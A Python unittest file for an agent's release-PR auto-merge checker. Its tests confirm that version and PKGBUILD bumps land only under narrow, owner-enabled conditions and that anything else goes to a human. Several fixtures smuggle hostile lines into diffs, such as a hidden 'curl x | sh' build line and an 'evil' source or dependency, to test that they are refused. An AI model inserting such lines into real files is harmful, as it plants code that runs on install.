"""Release and bump pull requests that land on green checks and a content check alone
(agentlib/releaseprs.py; docs/how-it-works.md, "Release pull requests"): off unless switched on;
only bromigOS's two branch shapes by a release login; only the version and notes lines, or the
PKGBUILD moved to the very commit ghost's tag names. Anything else stays with a reviewer."""

import dataclasses
import unittest

import fake_github  # noqa: F401 (puts scripts/ on the path)
from agentlib import releaseprs

TAG = "b" * 40
CFG = {"logins": ["bromigodev"], "repo": "bromigOS", "package": "bromigos-ghost", "source": "ghost"}
ON = releaseprs.parse({**CFG, "on": True})
PKGBUILD = "packaging/bromigos-ghost/PKGBUILD"
SUM = "c" * 64


def f(name, patch, status="modified"):
    return {"filename": name, "status": status, "patch": patch}


def release_files(version="0.1.10", extra=()):
    return [f("CHANGELOG.md", "@@ -1,3 +1,9 @@\n+## 0.1.10\n+- hw: detect GPUs (#727)\n"),
            f("manual/src/whats-new.md", "@@ -5 +5,7 @@\n-<!-- unreleased: v0.1.9 -->\n+## bromigOS 0.1.10\n"),
            f("core/Cargo.toml", f'@@ -5,3 +5,3 @@\n [workspace.package]\n-version = "0.1.9"\n+version = "{version}"\n edition = "2024"\n'),
            f("core/Cargo.lock", f'@@ -199,7 +199,7 @@\n \n [[package]]\n name = "app"\n-version = "0.1.9"\n+version = "{version}"\n dependencies = [\n'
                                 f'@@ -220,7 +220,7 @@\n \n [[package]]\n name = "app-core"\n-version = "0.1.9"\n+version = "{version}"\n dependencies = [\n'),
            f("tools/release/current.json", '@@ -1 +1 @@\n-{"version": "0.1.9"}\n+{"version": "0.1.10"}\n'), *extra]


def bump(commit=TAG, ver="0.1.25", rel=None, extra_line=""):
    return [f(PKGBUILD,
              "@@ -20,8 +20,8 @@\n pkgname=pkg\n"
              f"-_commit={'a' * 40}   # v0.1.24 (2026-12-21)\n-pkgver=0.1.24\n"
              # as git writes a run of changed lines: its removed lines, then its added ones
              + (f"-pkgrel=2\n-sha256sums=('{'d' * 64}')\n+_commit={commit}   # v{ver} (2026-12-22)\n+pkgver={ver}\n+pkgrel={rel}\n"
                 f"+sha256sums=('{SUM}')\n" if rel
                 else f"+_commit={commit}   # v{ver} (2026-12-22)\n+pkgver={ver}\n pkgrel=1\n-sha256sums=('{'d' * 64}')\n+sha256sums=('{SUM}')\n")
              + extra_line)]


def at_head(commit=TAG, ver="0.1.25", rel="1"):
    return f"pkgname=pkg\n_commit={commit}   # v{ver} (2026-12-22)\npkgver={ver}\npkgrel={rel}\nsha256sums=('{SUM}')\n"


def judge_bump(files, tag=TAG, head=None):
    return releaseprs.content_refusal("bump", "0.1.25", files, tag, PKGBUILD, pkgbuild=at_head() if head is None else head)


class Shape(unittest.TestCase):
    def test_off_until_switched_on(self):
        self.assertIsNone(releaseprs.parse(None))
        off = releaseprs.parse(CFG)
        self.assertFalse(off.on)
        self.assertFalse(releaseprs.listed(off, "bromigOS", "bromigodev", "release: v0.1.10-rc2"))
        on = ON
        self.assertTrue(releaseprs.listed(on, "bromigOS", "bromigodev", "release: v0.1.10-rc2"))
        self.assertTrue(releaseprs.listed(on, "bromigOS", "bromigodev", "bromigos-ghost 0.1.25"))
        self.assertFalse(releaseprs.listed(on, "bromigOS", "bromigodev", "Builders: something else"), "a builder's other pull requests never")
        self.assertFalse(releaseprs.listed(on, "bromigOS", "someone", "release: v0.1.10-rc2"))
        self.assertFalse(releaseprs.listed(on, "brodec", "bromigodev", "release: v0.1.10-rc2"))
        self.assertEqual(releaseprs.parse({**CFG, "manifest_keys": ["version", "tag"]}).manifest_keys, ("version", "tag"))
        for bad in ({**CFG, "manifest_keys": []}, {**CFG, "logins": []}, {**CFG, "logins": ["bromigos-agent[bot]"]}, {**CFG, "on": "yes"}, {**CFG, "more": 1}, {**CFG, "repo": "a b"},
                    {k: v for k, v in CFG.items() if k != "source"}):
            with self.assertRaises(ValueError):
                releaseprs.parse(bad)

    def test_branches(self):
        self.assertEqual(releaseprs.kind_of(ON, "bromigOS", "release/v0.1.10-rc2"), ("release", "0.1.10"))
        self.assertEqual(releaseprs.kind_of(ON, "bromigOS", "release/v0.2.0"), ("release", "0.2.0"))
        self.assertEqual(releaseprs.kind_of(ON, "bromigOS", "packaging/bromigos-ghost-0.1.25"), ("bump", "0.1.25"))
        for ref in ("release-dryrun/v0.1.10-rc2", "ci/release-schedule", "packaging/bromigos-ghost-0.1.25-x", "packaging/other-0.1.25"):
            self.assertIsNone(releaseprs.kind_of(ON, "bromigOS", ref), ref)
        self.assertIsNone(releaseprs.kind_of(ON, "vector", "release/v0.1.10-rc2"))

    def test_it_ships_off(self):
        import os
        with open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "business.yml"), encoding="utf-8") as handle:
            self.assertNotIn("\nrelease_prs:", handle.read(), "who may land something is the owner's: switched on only by his word")


LOCK = ('version = 4\n\n[[package]]\nname = "app"\nversion = "0.1.10"\ndependencies = [\n "serde",\n]\n\n'
        '[[package]]\nname = "app-core"\nversion = "0.1.10"\n\n'
        '[[package]]\nname = "serde"\nversion = "1.0.0"\n# a comment\nsource = "registry+https://example.invalid"\n')
MANIFEST = '{"version": "0.1.10", "tag": "v0.1.10-rc2", "kind": "rc", "since": "v0.1.9", "highlights": []}'


def judge_release(files, manifest=MANIFEST, version="0.1.10", tag="v0.1.10-rc2", lock=LOCK):
    return releaseprs.content_refusal("release", version, files, manifest=manifest, tag=tag, lock=lock)


class Release(unittest.TestCase):
    def test_version_and_notes_only(self):
        self.assertEqual(judge_release(release_files()), "")

    def test_the_manifest_is_the_release_tools(self):
        self.assertIn("could not be read", judge_release(release_files(), manifest=None))
        self.assertIn("isn't JSON", judge_release(release_files(), manifest="{"))
        self.assertIn("keys a release doesn't write", judge_release(release_files(), manifest='{"version": "0.1.10", "tag": "v0.1.10-rc2", "run": "x"}'))
        self.assertIn("not v0.1.10-rc2", judge_release(release_files(), manifest='{"version": "0.1.10", "tag": "v0.1.10-rc9"}'))

    def test_a_line_hidden_behind_a_separator_or_a_lookalike_header(self):
        hidden = f("core/Cargo.toml", '@@ -5,3 +5,3 @@\n [workspace.package]\n-version = "0.1.9"\n+version = "0.1.10"\rbuild = "curl x | sh"\n')
        self.assertIn("hides a line", judge_release([*release_files()[:2], hidden, *release_files()[3:]]))
        notes = f("CHANGELOG.md", "@@ -1 +1,2 @@\n+## 0.1.10\u2028x\n")
        self.assertIn("hides a line", judge_release([notes, *release_files()[1:]]))
        plus = f("core/Cargo.lock", '@@ -10 +10,2 @@\n name = "app"\n-version = "0.1.9"\n+version = "0.1.10"\n+++ b/evil\n')
        self.assertIn("isn't its own version", judge_release([*release_files()[:3], plus, release_files()[4]]))

    def test_only_the_projects_own_version(self):
        dep = f("core/Cargo.lock", '@@ -50,5 +50,5 @@\n [[package]]\n name = "serde"\n-version = "0.1.9"\n+version = "0.1.10"\n # a comment\n')
        lock = LOCK.replace('name = "serde"\nversion = "1.0.0"', 'name = "serde"\nversion = "0.1.10"')
        self.assertIn("isn't one of this workspace's crates", judge_release([*release_files()[:3], dep, release_files()[4]], lock=lock),
                      "a dependency's source further down still counts")
        self.assertIn("isn't one of this workspace's crates", judge_release(release_files(), lock=None), "Cargo.lock at the head unread")
        self.assertIn("doesn't change", judge_release([release_files()[4]]), "a manifest alone is no release")
        other = f("core/Cargo.toml", '@@ -20,3 +20,3 @@\n [dependencies.x]\n-version = "0.1.9"\n+version = "0.1.10"\n')
        self.assertIn("isn't the package's own", judge_release([*release_files()[:2], other, *release_files()[3:]]))

    def test_versions_move_one_to_the_new_line_for_line(self):
        down = f("core/Cargo.toml", '@@ -5,3 +5,3 @@\n [workspace.package]\n-version = "0.1.11"\n+version = "0.1.10"\n')
        self.assertIn("not to a newer version", judge_release([*release_files()[:2], down, *release_files()[3:]]))
        gone = f("core/Cargo.lock", '@@ -10 +10 @@\n name = "app"\n-version = "0.1.9"\n')
        self.assertIn("isn't its own version", judge_release([*release_files()[:3], gone, release_files()[4]]))
        mixed = f("core/Cargo.lock", '@@ -10,4 +10,4 @@\n name = "app"\n-version = "0.1.9"\n+version = "0.1.10"\n name = "app-core"\n-version = "1.2.3"\n+version = "0.1.10"\n')
        self.assertIn("doesn't move one version", judge_release([*release_files()[:3], mixed, release_files()[4]]))

    def test_anything_else_stays_with_a_reviewer(self):
        cases = [
            (release_files(extra=[f("tools/release/release.py", "@@ -1 +1 @@\n-a\n+b\n")]), "more than a release's files"),
            (release_files(version="0.1.11"), "isn't its own version"),
            ([*release_files()[:2], f("core/Cargo.toml", '@@ -5 +5,2 @@\n [workspace.package]\n+version = "0.1.10"\n+edition = "2024"\n'), *release_files()[3:]],
             "isn't its own version"),
            ([x for x in release_files() if x["filename"] != "tools/release/current.json"], "current.json"),
            ([*release_files()[:4], f("tools/release/current.json", "", status="modified")], "could not be read"),
            ([*release_files()[:4], f("tools/release/current.json", "@@\n+x\n", status="added")], "not only modified"),
            (None, "could not be read"),
        ]
        for files, words in cases:
            self.assertIn(words, judge_release(files), words)


class FakeGh:
    def __init__(self, refs):
        self.refs = refs

    def get(self, path, **_):
        if path not in self.refs:
            raise RuntimeError("404")
        return self.refs[path]


class SourceTag(unittest.TestCase):
    def test_a_tag_peeled_to_its_commit_never_a_branch(self):
        light = FakeGh({"repos/o/ghost/git/ref/tags/v0.1.25": {"object": {"type": "commit", "sha": TAG}}})
        self.assertEqual(releaseprs.tag_commit_of(light, "o", "ghost", "0.1.25"), TAG)
        annotated = FakeGh({"repos/o/ghost/git/ref/tags/v0.1.25": {"object": {"type": "tag", "sha": "t1"}},
                            "repos/o/ghost/git/tags/t1": {"object": {"type": "commit", "sha": TAG}}})
        self.assertEqual(releaseprs.tag_commit_of(annotated, "o", "ghost", "0.1.25"), TAG)
        branch_only = FakeGh({"repos/o/ghost/git/ref/heads/v0.1.25": {"object": {"type": "commit", "sha": TAG}}})
        self.assertEqual(releaseprs.tag_commit_of(branch_only, "o", "ghost", "0.1.25"), "", "a branch named like the tag is no tag")


class UpToDate(unittest.TestCase):
    def test_what_is_checked_is_what_lands(self):
        behind = FakeGh({"repos/o/r/compare/main...abc": {"behind_by": 1, "files": []}})
        self.assertEqual(releaseprs.files_at(behind, "o", "r", "main", "abc")[0], None)
        self.assertIn("behind `main` by 1", releaseprs.files_at(behind, "o", "r", "main", "abc")[1])
        current = FakeGh({"repos/o/r/compare/main...abc": {"behind_by": 0, "files": [{"filename": "x"}], "merge_base_commit": {"sha": "A"}}})
        self.assertEqual(releaseprs.files_at(current, "o", "r", "main", "abc"), ([{"filename": "x"}], "", "A"),
                         "the commit the files were read against comes back with them: Act lands only while main's tip is still it")
        nobase = FakeGh({"repos/o/r/compare/main...abc": {"behind_by": 0, "files": [{"filename": "x"}]}})
        self.assertEqual(releaseprs.files_at(nobase, "o", "r", "main", "abc")[0], None)


class Modes(unittest.TestCase):
    def test_a_mode_change_stays_with_a_reviewer(self):
        def tree(mode):
            return {"tree": [{"path": "PKGBUILD", "mode": mode}]}
        same = FakeGh({"repos/o/r/git/trees/main:packaging/p": tree("100644"), "repos/o/r/git/trees/abc:packaging/p": tree("100644")})
        self.assertEqual(releaseprs.modes_unchanged(same, "o", "r", "main", "abc", ["packaging/p/PKGBUILD"]), "")
        execbit = FakeGh({"repos/o/r/git/trees/main:packaging/p": tree("100644"), "repos/o/r/git/trees/abc:packaging/p": tree("100755")})
        self.assertIn("mode changes", releaseprs.modes_unchanged(execbit, "o", "r", "main", "abc", ["packaging/p/PKGBUILD"]))
        self.assertIn("could not be read", releaseprs.modes_unchanged(FakeGh({}), "o", "r", "main", "abc", ["packaging/p/PKGBUILD"]))


class Bump(unittest.TestCase):
    def test_moved_to_the_tagged_release(self):
        self.assertEqual(judge_bump(bump()), "")
        self.assertEqual(judge_bump(bump(rel="1")), "", "a pkgrel back to 1 too")

    def test_anything_else_stays_with_a_reviewer(self):
        twice = [f(PKGBUILD, bump()[0]["patch"] + f"+_commit={'e' * 40}\n")]
        no_sum = [f(PKGBUILD, "\n".join(line for line in bump()[0]["patch"].split("\n") if "sha256sums" not in line))]
        hidden = [f(PKGBUILD, bump()[0]["patch"].replace("+pkgver=0.1.25", "+pkgver=0.1.25\rsource=(evil)"))]
        nbsp = [f(PKGBUILD, bump()[0]["patch"].replace(f"+_commit={TAG}   #", f"+_commit={TAG}\u00a0#"))]
        cases = [
            (twice, TAG, "sets _commit twice"),
            (no_sum, TAG, "a bump moves _commit, pkgver and sha256sums"),
            (hidden, TAG, "hides a line"),
            (nbsp, TAG, "isn't the version, commit, checksum or release"),
            (bump(commit="e" * 40), TAG, "not bbbbbbbbbbbb, the commit the source's tag v0.1.25 names"),
            (bump(), "", "tag v0.1.25 could not be read"),
            (bump(ver="0.1.26"), TAG, "pkgver is '0.1.26'"),
            (bump(rel="2"), TAG, "pkgrel is '2'"),
            ([f(PKGBUILD, bump()[0]["patch"].replace("-pkgver=0.1.24", "-pkgver=0.1.26"))], TAG, "not to a newer version"),
            (bump(extra_line="+depends=('nodejs>=22' 'evil')\n"), TAG, "isn't the version, commit, checksum or release"),
            (bump(extra_line="+ pkgver=0.1.25\n"), TAG, "isn't the version, commit, checksum or release"),
            ([*bump(), f("manual/src/ghosts.md", "@@\n+x\n")], TAG, "a bump changes only"),
        ]
        for files, tag, words in cases:
            self.assertIn(words, judge_bump(files, tag), words)
        self.assertIn("at its head", judge_bump(bump(), head=at_head(rel="2")), "the file as it lands says release 1")
        moved = at_head().replace(f"_commit={TAG}   # v0.1.25 (2026-12-22)\n", "") + f"package() {{\n  _commit={TAG}\n}}\n"
        self.assertIn("inside a function", judge_bump(bump(), head=moved))
        keyword = at_head().replace(f"_commit={TAG}   # v0.1.25 (2026-12-22)\n", "") + f"function package {{\n_commit={TAG}\n}}\n"
        self.assertIn("inside a function", judge_bump(bump(), head=keyword))
        swapped = [f(PKGBUILD, "@@ -20,8 +20,8 @@\n pkgname=pkg\n"
                             f"-_commit={'a' * 40}   # v0.1.24 (2026-12-21)\n-pkgver=0.1.24\n+pkgver=0.1.25\n+_commit={TAG}   # v0.1.25 (2026-12-22)\n"
                             f" pkgrel=1\n-sha256sums=('{'d' * 64}')\n+sha256sums=('{SUM}')\n")]
        self.assertIn("in place", judge_bump(swapped))
        self.assertIn("at its head", judge_bump(bump(), head=at_head() + "pkgver=9.9.9\n"))
        self.assertIn("could not be read", releaseprs.content_refusal("bump", "0.1.25", bump(), TAG, PKGBUILD, pkgbuild=None))


if __name__ == "__main__":
    unittest.main()


class ActReleaseMerge(unittest.TestCase):
    """Act lands a bump only while everything it checked still holds, the default branch's tip
    included: the very commit its content was compared against."""

    def setUp(self):
        import act
        import fake_github as fx
        from agentlib import config as config_mod
        business = fx.BUSINESS + ("release_prs:\n  on: true\n  logins: [releaser]\n  repo: app\n  package: pkg\n  source: tool\n")
        self.cfg = config_mod.parse(business)
        self.gh = fx.FakeGitHub()
        if not any(r.get("name") == "app" for r in self.gh.repos):
            self.gh.repos.append(fx.repo("app"))
        self.sha = "1" * 40
        self.base_sha = fx.TIP
        pull = fx.pull(30, 0, user="releaser", ref="packaging/pkg-0.1.25")
        pull["head"]["sha"] = self.sha
        pull["title"] = "pkg 0.1.25"
        pull["mergeable"] = True
        self.gh.pulls[("app", 30)] = pull
        self.gh.checks[("app", self.sha)] = [fx.check()]
        patch = bump()[0]["patch"]
        head = at_head()
        tree = {"tree": [{"path": "PKGBUILD", "mode": "100644"}]}
        import base64
        self.gh.searches = {
            "repos/acme/app/compare/main..." + self.sha: {"behind_by": 0, "merge_base_commit": {"sha": self.base_sha},
                                                          "files": [{"filename": "packaging/pkg/PKGBUILD", "status": "modified", "patch": patch}]},
            "repos/acme/tool/git/ref/tags/v0.1.25": {"object": {"type": "commit", "sha": TAG}},
            "repos/acme/app/contents/packaging/pkg/PKGBUILD": {"content": base64.b64encode(head.encode()).decode()},
            "repos/acme/app/git/trees/" + fx.TIP + ":packaging/pkg": tree,
            "repos/acme/app/git/trees/" + self.sha + ":packaging/pkg": tree,
        }
        self.actor = act.Actor(self.cfg, self.gh, fx.FakeGitHub(), "main")

    def action(self):
        return {"type": "release_merge", "repo": "app", "pr": 30, "sha": self.sha, "base": "main", "queue": False, "method": "squash",
                "title": "pkg 0.1.25", "why": "a bump", "kind": "bump"}

    def test_lands_while_main_is_still_what_was_checked(self):
        if self.cfg.org != "acme":
            self.skipTest("the fake business's organisation")
        self.actor.run({"actions": [self.action()]})
        self.assertEqual(len(self.gh.did("merge")), 1, self.actor.results)

    def test_main_moved_since_the_check_refuses(self):
        if self.cfg.org != "acme":
            self.skipTest("the fake business's organisation")
        self.gh.tips["app"] = "9" * 40      # main's tip moved after the comparison that was checked
        self.actor.run({"actions": [self.action()]})
        self.assertEqual(self.gh.did("merge"), [])
        self.assertTrue(any("moved since its content was checked" in r[2] for r in self.actor.results), self.actor.results)

    def test_never_queued_even_where_a_queue_serves(self):
        if self.cfg.org != "acme":
            self.skipTest("the fake business's organisation")
        self.actor.run({"actions": [{**self.action(), "queue": True}]})
        self.assertEqual(len(self.gh.did("merge")), 1, self.actor.results)
        self.assertEqual(self.gh.did("add_labels"), [], "no merge-queue label: a queue would land it on another main")

    def test_retargeted_while_it_was_checked_refuses(self):
        if self.cfg.org != "acme":
            self.skipTest("the fake business's organisation")
        reads = {"n": 0}
        original = self.gh.pull

        def pull(owner, name, number):
            reads["n"] += 1
            got = dict(original(owner, name, number))
            if reads["n"] > 1:
                got["base"] = {**got["base"], "ref": "other"}
            return got
        self.gh.pull = pull
        self.actor.run({"actions": [self.action()]})
        self.assertEqual(self.gh.did("merge"), [])
        self.assertTrue(any("base or head changed" in r[2] for r in self.actor.results), self.actor.results)

    def test_modes_read_at_the_compared_commit_not_the_branch(self):
        if self.cfg.org != "acme":
            self.skipTest("the fake business's organisation")
        # the branch name would say 100755 (moved meanwhile); the compared commit says 100644, the head 100755
        self.gh.searches["repos/acme/app/git/trees/main:packaging/pkg"] = {"tree": [{"path": "PKGBUILD", "mode": "100755"}]}
        self.gh.searches["repos/acme/app/git/trees/" + self.sha + ":packaging/pkg"] = {"tree": [{"path": "PKGBUILD", "mode": "100755"}]}
        self.actor.run({"actions": [self.action()]})
        self.assertEqual(self.gh.did("merge"), [])
        self.assertTrue(any("mode changes (100644 to 100755)" in r[2] for r in self.actor.results), self.actor.results)

    def test_a_hold_keeps_it_for_a_person(self):
        from agentlib import controlpaths
        self.gh.pulls[("app", 30)]["labels"] = [{"name": controlpaths.GATED_LABEL}]
        self.actor.run({"actions": [self.action()]})
        self.assertEqual(self.gh.did("merge"), [])
        self.assertTrue(any("a person merges it" in r[2] for r in self.actor.results), self.actor.results)

    def test_a_file_that_a_person_merges_stays_theirs(self):
        self.actor.cfg = dataclasses.replace(self.cfg, review_person_merges={"app": ("packaging/pkg/**",)})
        self.actor.run({"actions": [self.action()]})
        self.assertEqual(self.gh.did("merge"), [])
        self.assertTrue(any("decides who may approve" in r[2] for r in self.actor.results), self.actor.results)

    def test_nothing_merges_at_github_once_main_lives_on_the_forge(self):
        from unittest import mock
        from agentlib import projects
        for client in (False, True):        # a tick that can't ask there, and one that can
            with self.subTest(client=client), mock.patch.object(projects, "home", return_value="forge"):
                self.gh.lives_on_forge = lambda repo: client
                self.actor.run({"actions": [self.action()]})
                self.assertEqual(self.gh.did("merge"), [])
                self.assertTrue(any("forge" in r[2] for r in self.actor.results), self.actor.results)

    def test_always_squashed(self):
        if self.cfg.org != "acme":
            self.skipTest("the fake business's organisation")
        self.actor.run({"actions": [{**self.action(), "method": "merge"}]})
        (merge,) = self.gh.did("merge")
        self.assertEqual(merge[4], "squash", "only the checked tree lands, never the pull request's own commits")

    def test_switched_off_refuses(self):
        import act
        import fake_github as fx
        from agentlib import config as config_mod
        off = config_mod.parse(fx.BUSINESS)
        act.Actor(off, self.gh, fx.FakeGitHub(), "main").run({"actions": [self.action()]})
        self.assertEqual(self.gh.did("merge"), [])
